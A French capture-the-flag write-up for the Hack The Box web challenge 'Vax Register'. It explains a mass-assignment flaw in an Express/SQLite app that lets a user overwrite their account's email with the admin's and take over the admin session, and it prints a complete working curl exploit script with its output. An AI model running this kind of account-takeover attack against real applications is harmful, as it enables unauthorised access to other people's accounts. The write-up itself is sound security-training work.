# Writeup — Vax Register

**Catégorie :** web
**Cible :** `http://127.0.0.1:1337` (instance Docker locale ; le vrai challenge tourne sur une instance HTB distante)
**Flag :** non récupéré — seule l'instance locale a été exploitée, elle ne contient que le faux flag `HTB{f4k3_fl4g_f0r_t3st1ng}` (placeholder du build). Voir la section Flag.

## Résumé

Application Node/Express « COVID-19 Vaccine Pre-Registration ». Le flag n'est affiché sur `/home` que si l'utilisateur authentifié a pour `username` la valeur `admin`. L'identité est portée uniquement par l'**email** inscrit dans le JWT. Une faille de **mass-assignment** dans `/api/enroll` permet d'écraser la colonne `email` de sa propre ligne avec celle de l'admin (`admin@vax-prereg.gov`). Après un re-login, le JWT porte l'email de l'admin ; `/home` résout alors la ligne admin et rend le flag.

## Reconnaissance

Stack :
- Express 4 + `body-parser` + `cookie-parser`
- Rendu Nunjucks (`autoescape: true`)
- Base SQLite via `sqlite-async` (requêtes paramétrées partout… sauf le nom des colonnes)
- Sessions par JWT HS256 (`jsonwebtoken`), secret aléatoire de 15 caractères généré au build (`Dockerfile`) → non brute-forçable, pas d'attaque sur le JWT.

Endpoints (`challenge/routes/index.js`) :
- `POST /api/register` — crée un compte (`checkUser` interdit un `username`/`email` déjà pris).
- `POST /api/login` — vérifie `username`+`password`, signe un JWT `{ email: user.email }` et le pose dans le cookie `session`.
- `GET /home` (auth) — `getUser(jwt.email)` → si `username == "admin"`, charge `getStats()` et rend `adminStats.flag` dans `form.html`.
- `POST /api/enroll` (auth) — enregistre les champs du formulaire de l'utilisateur via `addRecord`.
- `GET /logout`.

Gating du flag (`routes/index.js`, route `/home`) :
```js
if (user.username == "admin") {
    return db.getStats().then(adminStats => res.render('form.html', { formData, adminStats }));
}
```
Et `form.html` : `{% if adminStats %} ... <p>{{ adminStats.flag }}</p> ... {% endif %}`.

## Vulnérabilité

**Mass-assignment** dans `Database.addRecord` (`challenge/database.js`) :
```js
for (const [ key, value ] of Object.entries(userRecords)) {
    if (key.match(/^[a-z0-9_]+$/i)) {          // filtre les NOMS de colonnes
        validFields += `, ${key} = ?`;          // clé JSON -> nom de colonne, directement
        fieldRecords.push(userRecords[key]);
    }
}
let sqlQuery = `UPDATE userData SET ${validFields.substring(1)} WHERE username = ?`;
```
Les **clés** du JSON envoyé à `/api/enroll` deviennent les colonnes mises à jour. Le filtre `/^[a-z0-9_]+$/i` bloque une injection SQL dans le nom de colonne, mais n'empêche pas d'utiliser un **vrai** nom de colonne non prévu par le formulaire. Le front n'envoie jamais `email`, mais rien côté serveur ne l'interdit : on peut donc réécrire la colonne `email` de sa propre ligne.

Deux détails rendent l'attaque possible :
1. La colonne `email` n'a **pas** de contrainte `UNIQUE` (seul `username` en a — cf. le `CREATE TABLE` dans `migrate()`). On peut donc dupliquer l'email de l'admin.
2. L'identité admin sur `/home` ne dépend que de l'email porté par le JWT. `getUser` fait `SELECT username FROM userData WHERE email = ?` et renvoie la **première** ligne ; l'admin ayant `id = 1`, il sort en premier → `username == "admin"`.

## Exploitation

Chaîne confirmée en local (le script sort bien le flag) :

| Étape | Requête | Effet |
|-------|---------|-------|
| 1 | `POST /api/register` `{"username":"pwn","password":"pwnpass","email":"pwn@x.com"}` | crée le compte attaquant |
| 2 | `POST /api/login` `{"username":"pwn","password":"pwnpass"}` | JWT `{email: pwn@x.com}` dans le cookie `session` |
| 3 | `POST /api/enroll` `{"email":"admin@vax-prereg.gov"}` | la colonne `email` de notre ligne prend l'email de l'admin |
| 4 | `POST /api/login` (re-login, mêmes identifiants) | `loginUser` renvoie désormais `admin@vax-prereg.gov` → nouveau JWT avec l'email admin |
| 5 | `GET /home` | `getUser('admin@vax-prereg.gov')` renvoie la ligne admin (id=1) → `username == "admin"` → le flag est rendu dans la page |

Script d'exploitation :
```bash
#!/bin/bash
set -e
URL="${1:-http://127.0.0.1:1337}"
U="pwn_$RANDOM"; P="pwnpass"; JAR=$(mktemp)
ADMIN_EMAIL="admin@vax-prereg.gov"

# 1. Register
curl -s "$URL/api/register" -H 'Content-Type: application/json' \
  --data-raw "{\"username\":\"$U\",\"password\":\"$P\",\"email\":\"$U@x.com\"}"

# 2. Login (JWT email = $U@x.com)
curl -s -c "$JAR" "$URL/api/login" -H 'Content-Type: application/json' \
  --data-raw "{\"username\":\"$U\",\"password\":\"$P\"}"

# 3. Enroll : mass-assignment sur la colonne email
curl -s -b "$JAR" "$URL/api/enroll" -H 'Content-Type: application/json' \
  --data-raw "{\"email\":\"$ADMIN_EMAIL\"}"

# 4. Re-login : le JWT porte maintenant l'email admin
curl -s -c "$JAR" "$URL/api/login" -H 'Content-Type: application/json' \
  --data-raw "{\"username\":\"$U\",\"password\":\"$P\"}"

# 5. Récupération du flag
curl -s -b "$JAR" "$URL/home" | grep -oE 'HTB\{[^}]*\}' | head -n1
```

Sortie obtenue en local :
```
[1] Register...   {"message":"User registered successfully!"}
[2] Login...      {"message":"User authenticated successfully!"}
[3] Enroll...     {"message":"Your submission is saved successfully!"}
[4] Re-login...   {"message":"User authenticated successfully!"}
[5] GET /home →   HTB{f4k3_fl4g_f0r_t3st1ng}
```

## Flag

**Non résolu contre une instance réelle.** L'exploitation n'a été menée que contre le build Docker local (`http://127.0.0.1:1337`), dont la migration (`database.js`) insère un faux flag codé en dur :
```sql
INSERT INTO adminStats (total_applications,total_diagnosed,flag)
VALUES (53400,12500,'HTB{f4k3_fl4g_f0r_t3st1ng}');
```
Le transcript ne contient donc que ce placeholder : `HTB{f4k3_fl4g_f0r_t3st1ng}`. Le vrai flag s'obtient en lançant le même script contre l'instance distante HTB du challenge :
```bash
./exploit.sh http://<IP_CIBLE>:<PORT>
```

## Fichiers clés

- `/home/felix/Downloads/ctf/web_vax_register/challenge/database.js` — `addRecord` (mass-assignment), schéma (`email` sans `UNIQUE`), faux flag dans `adminStats`.
- `/home/felix/Downloads/ctf/web_vax_register/challenge/routes/index.js` — `/api/enroll`, `/api/login` (JWT `{email}`), `/home` (gating `username == "admin"`).
- `/home/felix/Downloads/ctf/web_vax_register/challenge/middleware/AuthMiddleware.js` — décode le JWT, expose `req.data.email`.
- `/home/felix/Downloads/ctf/web_vax_register/challenge/helpers/JWTHelper.js` — JWT HS256, secret aléatoire (non attaquable).
- `/home/felix/Downloads/ctf/web_vax_register/challenge/views/form.html` — rend `adminStats.flag`.
- `/home/felix/Downloads/ctf/web_vax_register/Dockerfile` — génère secret + mot de passe admin au build.
